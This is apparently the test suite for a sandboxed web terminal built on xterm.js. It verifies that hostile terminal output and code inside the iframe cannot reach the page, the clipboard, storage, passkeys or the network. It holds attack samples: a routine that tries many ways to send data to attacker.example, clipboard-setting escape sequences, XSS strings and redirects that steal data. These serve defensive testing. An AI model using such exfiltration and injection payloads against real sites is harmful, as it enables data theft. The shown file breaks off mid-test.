// The proof of the frame. A machine that is hostile writes to the terminal, and may one
// day find a fault in it: neither gives it the page, its keys, its passkey or the network.
import { after, before, describe, test } from 'node:test'
import assert from 'node:assert/strict'
import { createSocket } from 'node:dgram'
import { readFileSync } from 'node:fs'
import { ENGINES, mountTerminal, print, refusals, SITE, startBrowser } from './browser.mjs'
import { OPEN } from './host.mjs'

// Every way out this suite knows, each to a name of its own. Run in a page or in a frame.
const reachOut = async (stun) => {
  const to = (name) => `https://${name}.attacker.example/`
  const add = (tag, properties) => document.body.appendChild(Object.assign(document.createElement(tag), properties))
  const attempts = {
    fetch: () => fetch(to('fetch'), { mode: 'no-cors' }),
    beacon: () => navigator.sendBeacon(to('beacon'), 'x'),
    socket: () => { new WebSocket(to('socket').replace('https', 'wss')) },
    events: () => { new EventSource(to('events')) },
    image: () => { add('img', { src: to('image') }) },
    video: () => { add('video', { src: to('video'), preload: 'auto' }) },
    script: () => { add('script', { src: to('script') }) },
    style: () => { add('link', { rel: 'stylesheet', href: to('style') }) },
    font: () => new FontFace('Stolen', `url(${to('font')})`).load(),
    frame: () => { add('iframe', { src: to('frame') }) },
    form: () => { add('iframe', { name: 'hole' }); add('form', { action: to('form'), target: 'hole' }).submit() },
    popup: () => { window.open(to('popup')) },
    // Not http: past the browser's proxy, by UDP.
    rtc: async () => {
      const connection = new RTCPeerConnection({ iceServers: [{ urls: stun }] })
      connection.createDataChannel('x')
      await connection.setLocalDescription(await connection.createOffer())
    }
  }
  for (const attempt of Object.values(attempts)) {
    try { Promise.resolve(attempt()).catch(() => {}) } catch { /* the wall */ }
  }
  await new Promise((done) => setTimeout(done, 1500))
}

test('whatever the library gives no width is counted as an accent', () => {
  const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8')
  const [, bare] = /^const BARE = String\.raw`(.*)`$/m.exec(read('../site/terminal/terminal.js'))
  const isBare = new RegExp(`[${bare}]`, 'u')
  const ranges = [...read('../node_modules/@xterm/xterm/src/common/input/UnicodeV6.ts').matchAll(/\[0x([0-9A-F]+), 0x([0-9A-F]+)\]/gi)].map(([, ...ends]) => ends.map((end) => parseInt(end, 16)))
  assert.ok(ranges.length > 100)
  const missed = ranges.flatMap(([from, to]) => Array.from({ length: to - from + 1 }, (_, at) => String.fromCodePoint(from + at))).filter((character) => !isBare.test(character))
  assert.deepEqual(missed, [])
})

for (const engine of ENGINES) {
  describe(engine, () => {
    let browser
    let stun
    let packets = 0
    before(async () => {
      browser = await startBrowser(engine)
      stun = createSocket('udp4').on('message', () => packets++)
      await new Promise((done) => stun.bind(0, '127.0.0.1', done))
    })
    after(async () => { stun?.close(); await browser?.close() })

    const reached = () => browser.host.refused.filter((name) => name.includes('attacker.example')).map((name) => name.replace(/^https?:\/\//, '').split('.')[0])
    const stunAddress = () => `stun:127.0.0.1:${stun.address().port}`

    const openPage = async () => {
      const page = await browser.newPage()
      await page.goto(SITE)
      await page.waitForSelector('h1')
      return page
    }

    test('the terminal draws, resizes and gives back what is typed, and the policy refuses nothing', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      await print(page, frame, 'plain \x1b[1mbold\x1b[0m \x1b[31mred\x1b[0m \x1b[38;2;10;200;90mtrue\x1b[0m \x1b[48;5;60m256\x1b[0m \x1b[4munder\x1b[0m \u2500\u2588\r\n')
      const drawn = await frame.evaluate(() => {
        const span = (text) => [...document.querySelectorAll('.xterm-rows span')].find((span) => span.textContent === text)
        return {
          origin: self.origin,
          colors: ['red', 'true'].map((text) => getComputedStyle(span(text)).color),
          ground: getComputedStyle(span('256')).backgroundColor,
          row: document.querySelector('.xterm-rows > div').getBoundingClientRect().height,
          fonts: [...document.fonts].map(({ family, status }) => `${family.replaceAll('"', '')} ${status}`)
        }
      })
      assert.deepEqual(drawn, {
        origin: 'null',
        colors: ['rgb(242, 149, 149)', 'rgb(10, 200, 90)'],
        ground: 'rgb(95, 95, 135)',
        row: 20,
        fonts: ['JetBrains Mono loaded', 'JetBrains Mono loaded']
      })

      const before = await page.evaluate(() => heard.sizes.at(-1))
      assert.equal(before.rows, 23)
      await page.evaluate(() => { box.style.width = '500px' })
      await page.waitForFunction((cols) => heard.sizes.at(-1).cols < cols * 0.6, before.cols)

      await page.evaluate(() => terminal.focus())
      await page.waitForFunction(() => document.activeElement?.tagName === 'IFRAME')
      await page.keyboard.type('ls')
      await page.keyboard.press('Enter')
      await page.waitForFunction(() => heard.typed === 'ls\r')

      assert.deepEqual([await refusals(page), page.said], [[], []])
      await page.context().close()
    })

    test('the answers to a file full of questions come together, whole, in their order, and before what a person does next', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      await page.evaluate(() => { globalThis.all = []; globalThis.said = (what, bytes) => all.push([what, String.fromCharCode(...bytes)]) })
      const ask = Array.from({ length: 5000 }, (_, at) => `\x1b[${at % 9 + 1}G\x1b[6n`).join('')
      await print(page, frame, ask)
      const all = await page.evaluate(() => globalThis.all.splice(0))
      assert.equal(all.map(([what, text]) => what === 'answered' && text).join(''), Array.from({ length: 5000 }, (_, at) => `\x1b[1;${at % 9 + 1}R`).join(''))
      assert.ok(all.length < 1000, `${all.length} messages`)
      for (const [, text] of all) assert.ok(text.length <= 4096 && /^(\x1b\[1;\dR)+$/.test(text), `${text.length} bytes, or one cut in two`)
      // The click that brings the keyboard, where a program asks for both: the terminal says that
      // it has it, and the person where they clicked, while one event is being handled.
      await print(page, frame, '\x1b[?1004h\x1b[?1000h\x1b[?1006h')
      await page.evaluate(() => { all.length = 0 }) // it said at once that it does not have it
      await page.mouse.click(200, 200)
      await page.waitForFunction(() => all.some(([, text]) => text.endsWith('m')))
      const [first, second] = await page.evaluate(() => globalThis.all)
      assert.deepEqual([first, second[0]], [['answered', '\x1b[I'], 'typed'])
      assert.match(second[1], /^\x1b\[<0;\d+;\d+M/)
      await page.context().close()
    })

    test('what a person does is told apart from what the terminal answers', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const said = () => page.evaluate(() => { const said = [heard.typed, heard.answered]; heard.typed = heard.answered = ''; return said })
      const is = async (typed, answered) => {
        await page.waitForFunction(([typed, answered]) => heard.typed.length >= typed && heard.answered.length >= answered, [typed.length, answered.length])
        await page.waitForTimeout(100)
        assert.deepEqual(await said(), [typed, answered])
      }
      await page.evaluate(() => terminal.focus())
      await page.waitForFunction(() => document.activeElement?.tagName === 'IFRAME')

      await print(page, frame, 'ab\x1b[6n\x1b[c')
      await is('', '\x1b[1;3R\x1b[?1;2c')
      await page.keyboard.press('ArrowUp')
      await is('\x1b[A', '')
      // Text that no key makes: dictated, or chosen on a phone's keyboard.
      await page.keyboard.insertText('d\u00e9j\u00e0')
      await is('d\u00e9j\u00e0', '')
      // Composed: Japanese, or an accent made of two keys.
      for (const text of ['\u65e5\u672c', '\u00ea']) {
        await frame.evaluate(async (text) => {
          const area = document.querySelector('textarea')
          area.dispatchEvent(new CompositionEvent('compositionstart'))
          area.value += text
          area.dispatchEvent(new CompositionEvent('compositionupdate', { data: text }))
          await new Promise((next) => setTimeout(next, 20))
          area.dispatchEvent(new CompositionEvent('compositionend', { data: text }))
        }, text)
        await is(text, '')
      }
      // Pasted from the menu: no key either. An escape in it could end the paste early.
      await print(page, frame, '\x1b[?2004h')
      await frame.evaluate(() => {
        const paste = new ClipboardEvent('paste', { bubbles: true, cancelable: true })
        Object.defineProperty(paste, 'clipboardData', { value: { getData: () => 'one\x1b[201~two' } })
        document.querySelector('textarea').dispatchEvent(paste)
      })
      await is('\x1b[200~one[201~two\x1b[201~', '')
      // Whole up to a megabyte, its marks included, and not at all beyond: half a paste would be
      // a command cut anywhere.
      const paste = (size) => frame.evaluate((size) => {
        const paste = new ClipboardEvent('paste', { bubbles: true, cancelable: true })
        Object.defineProperty(paste, 'clipboardData', { value: { getData: () => 'x'.repeat(size) } })
        document.querySelector('textarea').dispatchEvent(paste)
      }, size)
      await paste(1024 * 1024 - 11)
      await page.waitForFunction(() => heard.refused === 1)
      assert.equal((await said())[0], '')
      await paste(1024 * 1024 - 12)
      await page.waitForFunction(() => heard.typed)
      assert.ok((await said())[0] === `\x1b[200~${'x'.repeat(1024 * 1024 - 12)}\x1b[201~`)
      // A program that follows the mouse: moving over it is nobody's work, a click and the wheel are.
      await print(page, frame, '\x1b[?1003h\x1b[?1006h')
      await page.mouse.move(200, 200)
      await page.waitForFunction(() => heard.answered.startsWith('\x1b[<35;'))
      assert.equal((await said())[0], '')
      await page.mouse.down()
      await page.mouse.up()
      await page.waitForFunction(() => /^\x1b\[<0;\d+;\d+M\x1b\[<0;\d+;\d+m$/.test(heard.typed))
      assert.equal((await said())[1], '')
      await page.mouse.wheel(0, -100)
      await page.waitForFunction(() => heard.typed.startsWith('\x1b[<64;'))
      await page.context().close()
    })

    test('an address folded over several lines is copied in one piece, and the keys go to the machine otherwise', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page, { width: 400 })
      const address = `https://web-1.example/login?state=${'0123456789abcdef'.repeat(12)}`
      await print(page, frame, `Open this:\r\n${address}\r\n$ `)
      await frame.evaluate(() => {
        globalThis.copied = []
        document.addEventListener('copy', (event) => copied.push(event.clipboardData.getData('text/plain')))
      })
      const select = async () => {
        const { x, y } = await page.frameLocator('iframe').locator('.xterm-rows > div').nth(2).boundingBox()
        await page.mouse.click(x + 30, y + 10, { clickCount: 3 })
      }
      const copied = () => frame.evaluate(() => copied.splice(0))
      const mac = await frame.evaluate(() => /^(Mac|iP)/.test(navigator.platform))

      await select()
      await page.keyboard.press('Control+Shift+C')
      assert.deepEqual(await copied(), [address])
      await select()
      if (!mac) {
        await page.keyboard.press('Control+C')
        assert.deepEqual(await copied(), [address])
      } else await page.keyboard.press('Escape')
      assert.equal(await page.evaluate(() => heard.typed.replace('\x1b', '')), '')
      // Nothing is selected any more: it interrupts, and the other one still sends nothing.
      await page.keyboard.press('Control+C')
      await page.keyboard.press('Control+Shift+C')
      await page.keyboard.press('Control+Shift+F')
      await page.waitForFunction(() => heard.left === 1)
      assert.equal(await page.evaluate(() => heard.typed.replace('\x1b', '')), '\x03')
      await page.context().close()
    })

    test('bytes that are not UTF-8 are shown as the recording has them, and each piece is said drawn', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const show = (...bytes) => print(page, frame, Buffer.concat(bytes.map((part) => typeof part === 'string' ? Buffer.from(part) : Buffer.of(part))))
      const row = async (at) => (await page.frameLocator('iframe').locator('.xterm-rows > div').nth(at).textContent()).trimEnd()
      // The mark that some files begin with goes to the terminal like the rest, as in the recording.
      await frame.evaluate(() => {
        const { write } = Terminal.prototype
        globalThis.given = ''
        Terminal.prototype.write = function (text, ...rest) { given += text; return write.call(this, text, ...rest) }
      })
      await show('\ufeff')
      assert.equal(await frame.evaluate(() => given), '\ufeff')
      // The byte ends the sequence, so what follows is text, and hides or shows nothing.
      await show('\x1b', 0xff, '[8mshown')
      assert.match(await row(0), /\[8mshown$/)
      await show('\r\n\x1b[8mbefore\x1b', 0xff, '[0mafter')
      assert.equal(await row(1), '')
      await show('\x1b[0m\r\n', 0xff, 'x', 0xc3, 'y\ufeffz')
      assert.match(await row(2), /^\ufffdx\ufffdy\ufeff?z$/)
      // A character cut between two frames, one byte at a time: `print` waits until each is said drawn.
      await show('\r\n')
      for (const byte of Buffer.from('\u20ac')) await show(byte)
      await show('!')
      assert.equal(await row(3), '\u20ac!')
      assert.equal(await page.evaluate(() => heard.drawn), Buffer.byteLength('\ufeff\x1b_[8mshown\r\n\x1b[8mbefore\x1b_[0mafter\x1b[0m\r\n_x_y\ufeffz\r\n\u20ac!'))
      await page.context().close()
    })

    test('an order repeated two thousand million times stops at the size of the screen', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const { cols, rows } = await page.evaluate(() => heard.sizes.at(-1))
      const screen = () => frame.evaluate(() => [...document.querySelectorAll('.xterm-rows > div')].map((row) => row.textContent.trimEnd()))
      // How long it takes, and the longest time the page could do nothing.
      const read = (text) => page.evaluate(async (bytes) => {
        const [from, all] = [performance.now(), heard.drawn + bytes.length]
        let [last, held] = [from, 0]
        terminal.write(new Uint8Array(bytes))
        while (heard.drawn < all) {
          await new Promise((next) => setTimeout(next, 5))
          held = Math.max(held, performance.now() - last)
          last = performance.now()
        }
        return { took: last - from, held }
      }, [...Buffer.from(text)])

      const lines = Array.from({ length: rows }, (_, at) => `line ${at}`)
      const full = `\x1bc${lines.join('\r\n')}\x1b[2;1HA`
      const empty = [...lines.slice(0, 1), ...Array(rows - 1).fill('')]
      const AT_MOST = {
        b: [rows * cols, Array(rows).fill('A'.repeat(cols))],
        I: [cols, null],
        Z: [cols, null],
        L: [rows, empty],
        M: [rows, empty],
        S: [rows, Array(rows).fill('')],
        T: [rows, Array(rows).fill('')]
      }
      for (const [final, [most, left]] of Object.entries(AT_MOST)) {
        for (const count of [2147483647, most + 1]) {
          const { took } = await read(`${full}\x1b[${count}${final}`)
          assert.ok(took < 3000, `${count} ${final}: ${took} ms`)
        }
        if (left) {
          await print(page, frame, '\x1b[?25l')
          assert.deepEqual((await screen()).slice(0, -1), left.slice(0, -1), final)
        }
        // As much as a frame holds of the largest that passes.
        const order = `A\x1b[${most}${final}`
        const { took, held } = await read(order.repeat(28_000 / order.length))
        assert.ok(took < 30_000 && held < 1500, `28 KB of ${final}: ${took} ms, ${held} without an answer`)
      }
      // In insert mode, where each character moves a line.
      const inserted = await read(`\x1bc\x1b[4h${`\x1b[HA\x1b[${rows * cols}b`.repeat(2000)}`)
      assert.ok(inserted.took < 30_000 && inserted.held < 1500, `inserted: ${inserted.took} ms, ${inserted.held} without an answer`)
      await print(page, frame, '\x1bcend\x1b[H\x1b[4hA\x1b[2147483647b')
      assert.equal((await screen())[0], 'A'.repeat(cols))
      // In its turn, and as it was when it is small.
      await print(page, frame, '\x1bcab\x1b[3b!\r\n\x1b[2Ix\x1b[Zy')
      assert.deepEqual((await screen()).slice(0, 2), ['abbbb!', `${' '.repeat(16)}y`])
      assert.deepEqual(page.said, [])
      await page.context().close()
    })

    test('a letter keeps 16 accents, however many are put on it, and by whatever way', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const first = async () => (await page.frameLocator('iframe').locator('.xterm-rows > div').first().textContent()).trimEnd()
      const kept = async (text) => { await print(page, frame, `\x1bc${text}`); return first() }
      const accents = (count, accent = '\u0301') => accent.repeat(count)
      assert.equal(await kept(`a${accents(16)}b${accents(3)}c`), `a${accents(16)}b${accents(3)}c`)
      for (const more of [accents(300), `${accents(8, '\u06de')}${accents(300)}`, accents(40, '\x7f\u0301'), accents(40, '\x00\u0301'), accents(40, '\ufeff\u0301'), accents(40, '\u{e0100}'), accents(40, '\u{1e8d0}')]) {
        assert.ok([...await kept(`a${more}b`)].length <= 18, JSON.stringify(more.slice(0, 20)))
      }
      // Orders that end badly, after which the library still knows the letter: ignored, cut by a
      // character that none has, or closed by a byte that is a character in UTF-8.
      const BADLY = ['\x1b[1<a', '\x1b\u00e9', '\x1b[\u00e9', '\x1b_x\u009c', '\x1bP1<x\u009c']
      await frame.evaluate(() => {
        const { write } = Terminal.prototype
        Terminal.prototype.write = function (...given) {
          globalThis.longest = () => {
            const { active } = this.buffer
            const cells = Array.from({ length: active.length }, (_, at) => active.getLine(at)).flatMap((line) => Array.from({ length: line.length }, (_, x) => line.getCell(x).getChars()))
            return Math.max(...cells.map((characters) => [...characters].length))
          }
          return write.apply(this, given)
        }
      })
      for (const badly of BADLY) {
        await kept(`a${`${accents(16)}${badly}`.repeat(40)}`)
        assert.equal(await frame.evaluate(() => longest()), 17, JSON.stringify(badly))
      }
      // Across two frames too, and a letter after the first begins again.
      await print(page, frame, `\x1bca${accents(10)}`)
      await print(page, frame, `${accents(10)}b`)
      await print(page, frame, `${accents(10)}c`)
      await print(page, frame, `${accents(16)}d`)
      assert.equal(await first(), `a${accents(16)}b${accents(10)}c${accents(16)}d`)

      // Whole characters are counted, those of two halves too: cut between two frames, or between
      // two of the pieces that the library is given.
      const wide = '\u{1e8d0}'
      const bytes = Buffer.from(`a${accents(20, wide)}b`)
      await print(page, frame, '\x1bc')
      for (const byte of bytes) await print(page, frame, Buffer.of(byte))
      assert.equal(await first(), `a${accents(16, wide)}b`)
      for (const before of [254, 255, 256]) {
        assert.equal(await kept(`${'\0'.repeat(before - 2)}a${accents(20, wide)}b`), `a${accents(16, wide)}b`, `${before}`)
        assert.equal(await kept(`${'\0'.repeat(before - 2)}\u{1f600}b`), '\u{1f600}b', `${before}`)
      }

      const read = (text) => page.evaluate(async (text) => {
        const bytes = new TextEncoder().encode(text)
        const [from, all] = [performance.now(), heard.drawn + bytes.length]
        let [last, held] = [from, 0]
        terminal.write(bytes)
        while (heard.drawn < all) {
          await new Promise((next) => setTimeout(next, 5))
          held = Math.max(held, performance.now() - last)
          last = performance.now()
        }
        return [last - from, held]
      }, text)
      for (const text of [accents(128_000), ...BADLY.map((badly) => `${accents(16)}${badly}`.repeat(5000))]) {
        const [took, held] = await read(`\x1bca${text}`)
        assert.ok(took < 20_000 && held < 1500, `${JSON.stringify(text.slice(16, 24))}: ${took} ms, ${held} without an answer`)
      }
      // The library says nothing itself where the count is kept.
      assert.ok(await frame.evaluate(() => {
        const widths = new Terminal()._core.unicodeService._activeProvider
        const letter = widths.charProperties(97, 0)
        return Array.from({ length: 0x110000 }, (_, code) => widths.charProperties(code, 0) >> 3 | widths.charProperties(code, letter) >> 3).every((bits) => bits === 0)
      }))
      // Nor to the console, where each of those orders would leave a line.
      assert.deepEqual(page.said, [])
      await page.context().close()
    })

    test('nothing a machine prints leaves the terminal', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const state = () => page.evaluate(() => [document.title, location.href, history.length, document.documentElement.outerHTML, localStorage.length])
      const before = await state()
      const asked = browser.host.requests.length
      await frame.evaluate(() => {
        globalThis.copied = 0
        document.execCommand = () => copied++
        for (const name of ['readText', 'writeText']) navigator.clipboard[name] = async () => copied++
      })

      await print(page, frame, [
        '\x1b]0;stolen title\x07', '\x1b]2;stolen title\x1b\\', // the tab's title
        `\x1b]52;c;${Buffer.from('stolen').toString('base64')}\x07`, '\x1b]52;c;?\x07', // the clipboard, written and read
        '\x1b]8;;https://attacker.example/\x07click\x1b]8;;\x07', '\x1b]8;;javascript:alert(1)\x07me\x1b]8;;\x07', // links
        '<img src=x onerror=alert(1)><script>alert(1)</script>', // HTML, as text
        '\x1b]1337;File=inline=1:AAAA\x07', '\x1bPq#0;2;0;0;0~-\x1b\\', '\x1b_Gf=24;AAAA\x1b\\', // images
        '\x1b[8;9999;9999t', '\x1b[3;0;0t', '\x1b[5t', // the window's size and place
        '\x1b[999999999;999999999H', 'x\x1b[2147483647b', '\x1b[38;2;999;999;999m', '\x1b[1;99999r', // numbers out of range
        `\x1b]0;${'A'.repeat(200000)}`, '\x18', // a sequence that does not end
        `\x1b[${';'.repeat(5000)}m`, '\u202e\u200b\ufeff\ufffe', '\x1b[?1049h\x1b[?25l'
      ].join('') + '\x1bcstill here')

      assert.deepEqual(await state(), before)
      assert.equal(browser.host.requests.length, asked)
      assert.deepEqual(reached(), [])
      assert.deepEqual(await page.evaluate(() => [heard.typed, heard.left]), ['', 0])
      assert.equal(await frame.evaluate(() => copied), 0)
      assert.equal(await frame.evaluate(() => document.querySelectorAll('a, img, script:not([src])').length), 0)
      assert.match(await frame.evaluate(() => document.querySelector('.xterm-rows').textContent), /^still here/)
      assert.deepEqual([await refusals(page), page.said], [[], []])
      await page.context().close()
    })

    test('code running in the frame reaches neither the page, nor what it keeps', async () => {
      const page = await browser.newPage()
      await page.goto(`https://${OPEN}/`) // what the tab could be sent back to
      await page.goto(SITE)
      await page.evaluate(() => { localStorage.key = 'secret'; document.cookie = 'key=secret' })
      const frame = await mountTerminal(page)
      const outcomes = await frame.evaluate(async () => {
        const attempts = {
          document: () => parent.document.title,
          storage: () => parent.localStorage.key,
          ownStorage: () => localStorage.key,
          database: () => new Promise((done, failed) => { Object.assign(indexedDB.open('x'), { onsuccess: done, onerror: failed }) }),
          cookie: () => document.cookie,
          worker: () => navigator.serviceWorker.register('/terminal/xterm.js'),
          leadAway: () => { top.location.href = 'https://attacker.example/' },
          back: () => history.back(),
          go: () => history.go(-1),
          navigate: () => navigation.back(),
          evaluate: () => (0, eval)('1'),
          // Where the constructors taken away from this frame would be whole.
          innerFrame: () => document.body.appendChild(document.createElement('iframe')).contentWindow.document.title,
          connection: () => new RTCPeerConnection()
        }
        const outcomes = {}
        // From a timer: a debugger's own call, which this is, may evaluate text.
        await new Promise((done) => setTimeout(done))
        for (const [name, attempt] of Object.entries(attempts)) {
          try { await attempt(); outcomes[name] = 'done' } catch { outcomes[name] = 'refused' }
        }
        return outcomes
      })
      assert.equal(Object.keys(outcomes).length, 13)
      assert.deepEqual(Object.entries(outcomes).filter(([, outcome]) => outcome !== 'refused'), [])
      await page.waitForTimeout(500)
      assert.equal(page.url(), `${SITE}/`)
      assert.equal(await page.locator('iframe').getAttribute('sandbox'), 'allow-scripts')
      await page.context().close()
    })

    test('code running in the frame can neither use nor make a passkey', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const tryPasskeys = async (id) => {
        const rp = { id: 'shell.fivenines.io', name: 'x' }
        const options = {
          create: { rp, challenge: new Uint8Array(32), user: { id: new Uint8Array(32), name: 'x', displayName: 'x' }, pubKeyCredParams: [{ type: 'public-key', alg: -7 }] },
          get: { rpId: rp.id, challenge: new Uint8Array(32), allowCredentials: [{ type: 'public-key', id: new Uint8Array(id ?? 32) }], userVerification: 'required' }
        }
        if (!navigator.credentials) return ['no passkeys in this browser']
        const outcomes = {}
        for (const [name, publicKey] of Object.entries(options)) {
          try {
            const { rawId } = await navigator.credentials[name]({ publicKey })
            options.get.allowCredentials[0].id = rawId
            outcomes[name] = 'done'
          } catch (error) { outcomes[name] = error.name }
        }
        return [outcomes, [...new Uint8Array(options.get.allowCredentials[0].id)]]
      }

      let id
      if (engine === 'chromium') { // the one with a passkey that a test can hold
        const devtools = await page.context().newCDPSession(page)
        await devtools.send('WebAuthn.enable')
        await devtools.send('WebAuthn.addVirtualAuthenticator', { options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: true, hasUserVerification: true, isUserVerified: true } })
        const [inPage, made] = await page.evaluate(tryPasskeys)
        assert.deepEqual(inPage, { create: 'done', get: 'done' })
        id = made
      }
      const [inFrame] = await frame.evaluate(tryPasskeys, id)
      if (typeof inFrame === 'string') assert.deepEqual(await page.evaluate(tryPasskeys), [inFrame])
      else assert.deepEqual(inFrame, { create: 'NotAllowedError', get: 'NotAllowedError' })
      await page.context().close()
    })

    test('a terminal without its fonts still opens, and whoever writes first does not take its place', async () => {
      const page = await browser.newPage()
      await page.route('**/fonts/JetBrains*', (route) => route.abort())
      await page.context().addInitScript(() => { if (parent !== self) postMessage('a stranger', '*') })
      await page.goto(SITE)
      const frame = await mountTerminal(page)
      await print(page, frame, 'here')
      assert.match(await frame.evaluate(() => document.querySelector('.xterm-rows').textContent), /^here/)
      await page.context().close()
    })

    test('a link under another text is that text, and does nothing', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      await frame.evaluate(() => { globalThis.asked = []; for (const name of ['open', 'confirm']) globalThis[name] = () => { asked.push(name) } })
      await print(page, frame, '\x1b]8;;https://attacker.example/\x07click me\x1b]8;;\x07')
      const line = page.frameLocator('iframe').locator('.xterm-rows > div').first()
      const { x, y } = await line.boundingBox()
      await page.mouse.move(x + 20, y + 10)
      await page.waitForTimeout(200)
      await page.mouse.click(x + 20, y + 10)
      const seen = await frame.evaluate(() => [asked, document.querySelector('.xterm-rows').textContent, [...document.querySelectorAll('.xterm-rows span')].map((span) => getComputedStyle(span).textDecorationLine).filter((line) => line !== 'none')])
      assert.deepEqual([seen[0], seen[1].slice(0, 8), seen[2]], [[], 'click me', []])
      await page.context().close()
    })

    test('a terminal opened hidden, then shown, has the size of one opened there', async () => {
      const page = await openPage()
      await mountTerminal(page)
      const shown = await page.evaluate(() => heard.sizes)
      const later = await page.evaluate(async () => {
        const { openTerminal } = await import('/page/terminal-frame.js')
        const sizes = []
        box.replaceChildren()
        box.style.display = 'none'
        openTerminal(box, { title: 'x', sized: (size) => sizes.push(size), typed() {}, drawn() {}, gone() {} })
        await new Promise((done) => setTimeout(done, 700))
        box.style.display = ''
        await new Promise((done) => setTimeout(done, 700))
        return sizes
      })
      assert.deepEqual(later, shown)
      await page.context().close()
    })

    test('whatever its size before, the terminal fills its frame, beside its scrollbar', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page, { width: 1903 })
      await print(page, frame, 'line\r\n'.repeat(100))
      const straight = await page.evaluate(() => heard.sizes.at(-1).cols)
      for (const width of [48, 56, 64, 900]) {
        const sized = async (next, least, most) => {
          await page.evaluate((next) => { box.style.width = `${next}px` }, next)
          await page.waitForFunction(([least, most]) => heard.sizes.at(-1).cols >= least && heard.sizes.at(-1).cols <= most, [least, most])
        }
        await sized(width, 2, straight / 2)
        await sized(1903, straight - 1, straight + 1)
        await frame.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))))
        const { cols } = await page.evaluate(() => heard.sizes.at(-1))
        assert.ok(Math.abs(cols - straight) <= 1, `${cols} columns after ${width}px, ${straight} at first`)
        const [text, bar, edge] = await frame.evaluate(() => [document.querySelector('.xterm-screen').getBoundingClientRect().right, document.querySelector('.xterm .scrollbar.vertical').getBoundingClientRect().left, innerWidth])
        assert.ok(text <= bar && bar < edge, `the text ends at ${text}, the scrollbar starts at ${bar}, in ${edge}`)
      }
      await page.evaluate(() => { box.style.width = '9000px' })
      await page.waitForFunction(() => heard.sizes.at(-1).cols === 1000)
      await page.context().close()
    })

    test('the terminal does not start in a document that kept an origin', async () => {
      const answers = {}
      // The second one gets the page's own headers, but in WebKit, which asks for the first.
      for (const path of ['/terminal', '/%74erminal']) {
        const page = await browser.newPage()
        await page.goto(SITE + path)
        answers[path] = await page.evaluate(() => {
          const { port1, port2 } = new MessageChannel()
          postMessage(null, '*', [port2])
          return new Promise((done) => { port1.onmessage = () => done('a terminal'); setTimeout(() => done('nothing'), 1500) })
            .then((answer) => `${self.origin}: ${answer}`)
        })
        await page.context().close()
      }
      assert.deepEqual(answers, { '/terminal': 'null: a terminal', '/%74erminal': engine === 'webkit' ? 'null: a terminal' : `${SITE}: nothing` })
    })

    test('a terminal that is slow to come is waited for, and one that does not start is said, and closed', async () => {
      const page = await browser.newPage()
      await page.clock.install()
      let come
      const slow = new Promise((go) => { come = go })
      await page.route('**/terminal/xterm.js', async (route) => { await slow; await route.continue() })
      await page.goto(SITE)
      const start = () => page.evaluate(async () => {
        const { openTerminal } = await import('/page/terminal-frame.js')
        return new Promise((done) => openTerminal(document.body, { title: 'x', sized: () => done('sized'), gone: () => done(document.querySelectorAll('iframe').length) }))
      })
      const late = start()
      await page.waitForSelector('iframe')
      await page.clock.runFor(50_000)
      come()
      await page.waitForTimeout(200)
      await page.clock.runFor(1000)
      assert.equal(await late, 'sized')
      await page.reload()
      await page.route('**/terminal/xterm.js', (route) => route.abort())
      await page.goto(SITE)
      const gone = start()
      await page.waitForSelector('iframe')
      await page.clock.runFor(56_000)
      assert.equal(await gone, 0)
      await page.context().close()
    })

    test('fonts that are slow to come are not waited for, and not used once they are there', async () => {
      const page = await openPage()
      let come
      const slow = new Promise((go) => { come = go })
      await page.route('**/fonts/JetBrainsMono-*', async (route) => { await slow; await route.continue() })
      const from = performance.now()
      const frame = await mountTerminal(page)
      const took = performance.now() - from
      assert.ok(took > 4500 && took < 9000, `${took} ms`)
      come()
      await frame.waitForFunction(() => [...document.fonts].every(({ status }) => status === 'loaded'))
      await print(page, frame, 'text')
      assert.ok(!(await frame.evaluate(() => getComputedStyle(document.querySelector('.xterm-rows')).fontFamily)).includes('JetBrains'))
      await page.context().close()
    })

    test('a frame made inside the frame gets no terminal', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      const answer = await frame.evaluate(async () => {
        const inner = document.createElement('iframe')
        inner.srcdoc = '<div id="terminal"></div>' + ['xterm', 'terminal'].map((name) => `<script src="https://shell.fivenines.io/terminal/${name}.js"></script>`).join('')
        const { port1, port2 } = new MessageChannel()
        await new Promise((done) => { inner.onload = done; document.body.append(inner) })
        inner.contentWindow.postMessage(null, '*', [port2])
        return new Promise((done) => { port1.onmessage = () => done('a terminal'); setTimeout(() => done('nothing'), 1000) })
      })
      assert.equal(answer, 'nothing')
      await page.context().close()
    })

    test('code running in the frame reaches no network, where a page without a policy lets the same code out', async () => {
      const free = await browser.newPage()
      await free.goto(`https://${OPEN}/`)
      await free.evaluate(reachOut, stunAddress())
      await free.context().close()
      const out = reached()
      for (const name of ['fetch', 'beacon', 'socket', 'events', 'image', 'video', 'script', 'style', 'font', 'frame', 'form', 'popup']) {
        assert.ok(out.includes(name), `${name} reached nothing there either: it proves nothing here`)
      }
      if (engine === 'chromium') assert.ok(packets > 0, 'rtc sent nothing there either: it proves nothing here')

      const page = await openPage()
      const frame = await mountTerminal(page)
      const asked = browser.host.requests.length
      browser.host.refused.length = 0
      packets = 0
      await frame.evaluate(reachOut, stunAddress())
      assert.deepEqual([reached(), packets, browser.host.requests.slice(asked)], [[], 0, []])
      await page.context().close()
    })

    test('a frame that goes elsewhere takes nothing with it, and is closed once it has gone', async () => {
      const page = await openPage()
      const frame = await mountTerminal(page)
      browser.host.refused.length = 0
      await frame.evaluate(() => { setTimeout(() => { location.href = 'https://attacker.example/?stolen' }) })
      await page.waitForTimeout(500)
      assert.deepEqual(reached(), [])
      // Firefox refuses before it leaves: the terminal is still there.
      if (await page.locator('iframe').count()) await frame.evaluate(() => { setTimeout(() => { location.href = '/terminal?again' }) })
